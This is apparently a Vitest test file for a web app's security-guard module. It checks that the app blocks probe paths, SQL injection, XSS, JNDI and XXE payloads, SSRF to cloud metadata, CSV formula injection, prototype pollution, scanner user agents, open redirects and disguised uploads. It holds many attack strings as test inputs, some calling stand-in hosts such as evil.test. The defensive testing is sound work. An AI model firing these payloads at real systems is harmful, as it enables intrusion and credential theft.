import { describe, expect, it } from "vitest";
import {
  checkEdgeRateLimit,
  evaluatePasswordSecurity,
  isAllowedWebMethod,
  isBlockedAttackQuery,
  isBlockedProbePath,
  isBlockedScannerUserAgent,
  isBlockedSecurityHeader,
  isImpossibleTravel,
  isWeakPin,
  resetEdgeRateLimitForTest,
  sanitizeCsvCell,
  sanitizeRedirectPath,
  validateReceiptMagicBytes,
} from "../security-guard";

describe("web cybersecurity hardening guards", () => {
  it("blocks common exploit & scanner probes while allowing normal NUSARTA routes", () => {
    expect(isBlockedProbePath("/.env")).toBe(true);
    expect(isBlockedProbePath("/.git/config")).toBe(true);
    expect(isBlockedProbePath("/wp-login.php")).toBe(true);
    expect(isBlockedProbePath("/wp-admin/install.php")).toBe(true);
    expect(isBlockedProbePath("/phpmyadmin/index.php")).toBe(true);
    expect(isBlockedProbePath("/backup.sql")).toBe(true);
    expect(isBlockedProbePath("/../../etc/passwd")).toBe(true);
    expect(isBlockedProbePath("/%2e%2e/secret")).toBe(true);
    expect(isBlockedProbePath("/.aws/credentials")).toBe(true);
    expect(isBlockedProbePath("/.ssh/id_rsa")).toBe(true);
    expect(isBlockedProbePath("/backup.zip")).toBe(true);
    expect(isBlockedProbePath("/server-status")).toBe(true);
    expect(isBlockedProbePath("/upload-keystore.jks")).toBe(true);

    expect(isBlockedProbePath("/")).toBe(false);
    expect(isBlockedProbePath("/download")).toBe(false);
    expect(isBlockedProbePath("/app")).toBe(false);
    expect(isBlockedProbePath("/.well-known/security.txt")).toBe(false);
  });

  it("blocks unused Server Action and middleware-subrequest spoofing headers", () => {
    expect(
      isBlockedSecurityHeader((k) => (k === "next-action" ? "abc123" : null)),
    ).toBe(true);
    expect(
      isBlockedSecurityHeader((k) => (k === "x-middleware-subrequest" ? "middleware" : null)),
    ).toBe(true);
    expect(isBlockedSecurityHeader(() => null)).toBe(false);
  });

  it("allows only read-only HTTP methods on web worker routes", () => {
    expect(isAllowedWebMethod("GET")).toBe(true);
    expect(isAllowedWebMethod("HEAD")).toBe(true);
    expect(isAllowedWebMethod("OPTIONS")).toBe(true);
    expect(isAllowedWebMethod("POST")).toBe(false);
    expect(isAllowedWebMethod("TRACE")).toBe(false);
    expect(isAllowedWebMethod("DELETE")).toBe(false);
  });

  it("neutralizes CSV formula injection payloads and strips control characters", () => {
    expect(sanitizeCsvCell('=CMD|\' /C calc\'!A0')).toBe('\'=CMD|\' /C calc\'!A0');
    expect(sanitizeCsvCell("+HYPERLINK(\"http://evil.test\")")).toBe(
      '\'+HYPERLINK("http://evil.test")',
    );
    expect(sanitizeCsvCell("@SUM(A1:A10)")).toBe("'@SUM(A1:A10)");
    expect(sanitizeCsvCell("GoFood\u0000 Ayam Geprek")).toBe("GoFood Ayam Geprek");
    expect(sanitizeCsvCell("-50000")).toBe("-50000");
  });

  it("rejects weak or breached passwords and accepts strong combinations", () => {
    expect(evaluatePasswordSecurity("123456").ok).toBe(false);
    expect(evaluatePasswordSecurity("password").ok).toBe(false);
    expect(evaluatePasswordSecurity("12345678").ok).toBe(false);
    expect(evaluatePasswordSecurity("nusarta123").ok).toBe(false);
    expect(evaluatePasswordSecurity("abcdefgh").ok).toBe(false);

    expect(evaluatePasswordSecurity("Nusarta2026!").ok).toBe(true);
    expect(evaluatePasswordSecurity("Nusarta2026!").strength).toBe("strong");
    expect(evaluatePasswordSecurity("kopi2026").ok).toBe(true);
  });

  it("blocks SQLi, XSS, command-injection queries and offensive pentest scanners", () => {
    expect(isBlockedAttackQuery("?q=1%20UNION%20SELECT%20password%20FROM%20users")).toBe(true);
    expect(isBlockedAttackQuery("?q=1+UNION+SELECT+password+FROM+users")).toBe(true);
    expect(isBlockedAttackQuery("?q=1/**/UNION/**/SELECT/**/1")).toBe(true);
    expect(isBlockedAttackQuery("?next=<script>alert(1)</script>")).toBe(true);
    expect(isBlockedAttackQuery("?file=/etc/passwd")).toBe(true);
    expect(isBlockedAttackQuery("?q=${jndi:ldap://evil.test/a}")).toBe(true);
    expect(isBlockedAttackQuery("?q={{7*7}}")).toBe(true);
    expect(isBlockedAttackQuery("?filter[$ne]=1")).toBe(true);
    expect(isBlockedAttackQuery("?url=http://169.254.169.254/latest/meta-data/")).toBe(true);
    expect(isBlockedAttackQuery("?xml=<!ENTITY xxe SYSTEM 'file:///etc/passwd'>")).toBe(true);
    expect(isBlockedAttackQuery("?code=abc123&type=recovery")).toBe(false);

    expect(isBlockedScannerUserAgent("sqlmap/1.8.2#stable")).toBe(true);
    expect(isBlockedScannerUserAgent("Nikto/2.1.6")).toBe(true);
    expect(isBlockedScannerUserAgent("Nuclei - Open-source project")).toBe(true);
    expect(isBlockedScannerUserAgent("ffuf/2.1.0")).toBe(true);
    expect(
      isBlockedScannerUserAgent(
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0.0.0",
      ),
    ).toBe(false);
  });

  it("blocks external open-redirect targets and weak predictable 6-digit PINs", () => {
    expect(sanitizeRedirectPath("/app")).toBe("/app");
    expect(sanitizeRedirectPath("/download?tab=manual")).toBe("/download?tab=manual");
    expect(sanitizeRedirectPath("https://evil.example/phish")).toBe("/app");
    expect(sanitizeRedirectPath("//evil.example/phish")).toBe("/app");
    expect(sanitizeRedirectPath("/\\evil.example")).toBe("/app");

    expect(isWeakPin("000000")).toBe(true);
    expect(isWeakPin("123456")).toBe(true);
    expect(isWeakPin("654321")).toBe(true);
    expect(isWeakPin("345678")).toBe(true);
    expect(isWeakPin("121212")).toBe(true);
    expect(isWeakPin("482917")).toBe(false);
    expect(isWeakPin("739205")).toBe(false);
  });

  it("enforces edge sliding-window rate limits and flags impossible travel anomalies", () => {
    resetEdgeRateLimitForTest();
    const t0 = 1_700_000_000_000;
    expect(checkEdgeRateLimit("auth:1.2.3.4", 2, 60_000, t0)).toEqual({
      allowed: true,
      remaining: 1,
      retryAfterSeconds: 0,
    });
    expect(checkEdgeRateLimit("auth:1.2.3.4", 2, 60_000, t0 + 1000)).toEqual({
      allowed: true,
      remaining: 0,
      retryAfterSeconds: 0,
    });
    const blocked = checkEdgeRateLimit("auth:1.2.3.4", 2, 60_000, t0 + 2000);
    expect(blocked.allowed).toBe(false);
    expect(blocked.retryAfterSeconds).toBeGreaterThan(0);
    // Resets cleanly after window expires
    expect(checkEdgeRateLimit("auth:1.2.3.4", 2, 60_000, t0 + 61_000).allowed).toBe(true);

    const nowMs = Date.parse("2026-12-19T12:00:00Z");
    expect(
      isImpossibleTravel("Indonesia", "2026-12-19T11:45:00Z", "Singapore", nowMs),
    ).toBe(true);
    expect(
      isImpossibleTravel("Indonesia", "2026-12-19T11:45:00Z", "Indonesia", nowMs),
    ).toBe(false);
    expect(
      isImpossibleTravel("Indonesia", "2026-12-19T08:00:00Z", "Singapore", nowMs),
    ).toBe(false);
  });

  it("blocks prototype pollution, CRLF/null-byte smuggling, URL-override headers, and fake receipt uploads", () => {
    expect(isBlockedAttackQuery("?__proto__[admin]=true")).toBe(true);
    expect(isBlockedAttackQuery("?constructor[prototype][x]=1")).toBe(true);
    expect(isBlockedAttackQuery("?q=foo%0d%0aSet-Cookie:evil=1")).toBe(true);
    expect(isBlockedAttackQuery("?file=test%00.jpg")).toBe(true);
    expect(isBlockedProbePath("/%c0%afetc/passwd")).toBe(true);
    expect(isBlockedProbePath("/web.config")).toBe(true);
    expect(isBlockedScannerUserAgent("dalfox/2.9.0")).toBe(true);
    expect(isBlockedScannerUserAgent("Nmap Scripting Engine")).toBe(true);
    expect(isBlockedSecurityHeader((k) => (k === "x-original-url" ? "/admin" : null))).toBe(true);
    expect(isBlockedSecurityHeader((k) => (k === "x-rewrite-url" ? "/admin" : null))).toBe(true);
    expect(
      isBlockedSecurityHeader((k) => (k === "x-forwarded-host" ? "https://evil.test" : null)),
    ).toBe(true);

    // Valid JPEG, PNG, WebP, PDF signatures
    expect(validateReceiptMagicBytes(new Uint8Array([0xff, 0xd8, 0xff, 0xe0])).ok).toBe(true);
    expect(
      validateReceiptMagicBytes(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])).ok,
    ).toBe(true);
    expect(
      validateReceiptMagicBytes(
        new Uint8Array([0x52, 0x49, 0x46, 0x46, 0, 0, 0, 0, 0x57, 0x45, 0x42, 0x50]),
      ).ok,
    ).toBe(true);
    expect(validateReceiptMagicBytes(new Uint8Array([0x25, 0x50, 0x44, 0x46, 0x2d])).ok).toBe(true);

    // Malicious SVG / HTML disguised as .jpg must be rejected
    const fakeSvg = new TextEncoder().encode("<svg onload=alert(1)>");
    expect(validateReceiptMagicBytes(fakeSvg).ok).toBe(false);
    const fakeHtml = new TextEncoder().encode("<html><script>alert(1)</script></html>");
    expect(validateReceiptMagicBytes(fakeHtml).ok).toBe(false);
  });
});
